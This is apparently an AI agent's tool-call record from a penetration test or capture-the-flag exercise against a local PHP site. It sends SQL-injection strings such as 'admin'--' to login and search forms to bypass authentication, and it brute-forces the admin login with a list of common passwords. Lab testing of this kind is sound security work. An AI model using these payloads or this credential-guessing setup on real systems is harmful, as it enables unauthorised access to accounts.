# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_quote_dashdash","params":{"form":{"username":"admin'--"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"测试单引号+-- 无空格注释是否生效（区分转义/数据库类型）","tool_name":"do_http_request"},{"identifier":"login_quote_dashdash","params":{"form":{"password":"x","username":"admin'--"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"login.php 同样 payload 认证绕过","tool_name":"do_http_request"},{"identifier":"search_tab_quote","params":{"form":{"username":"admin'\t--"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"用制表符代替空格测试过滤器是否只拦空格","tool_name":"do_http_request"},{"identifier":"login_brute_common","params":{"concurrent":5,"exclude-size":"536","form":{"password":"{{params(p)}}","username":"admin"},"fuzztag":true,"max-body-size":400,"max-requests":45,"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php","variables":{"p":["admin","password","123456","12345678","admin123","password123","root","toor","letmein","qwerty","abc123","111111","123456789","adminadmin","test","beta","changeme","secret","P@ssw0rd","Passw0rd","phpabusers","php","abusers","administrator","master","welcome","iloveyou","monkey","dragon","football","sunshine","654321","666666","888888","123123","000000","admin1","admin2","admin666","flag","Admin123","Admin@123","admin@123","Password1"]}},"reason":"常见弱口令批量测试（排除 536 字节的错误页以突出差异）","tool_name":"do_http_request"}],"identifier":"dashdash_and_password_brute"}
```

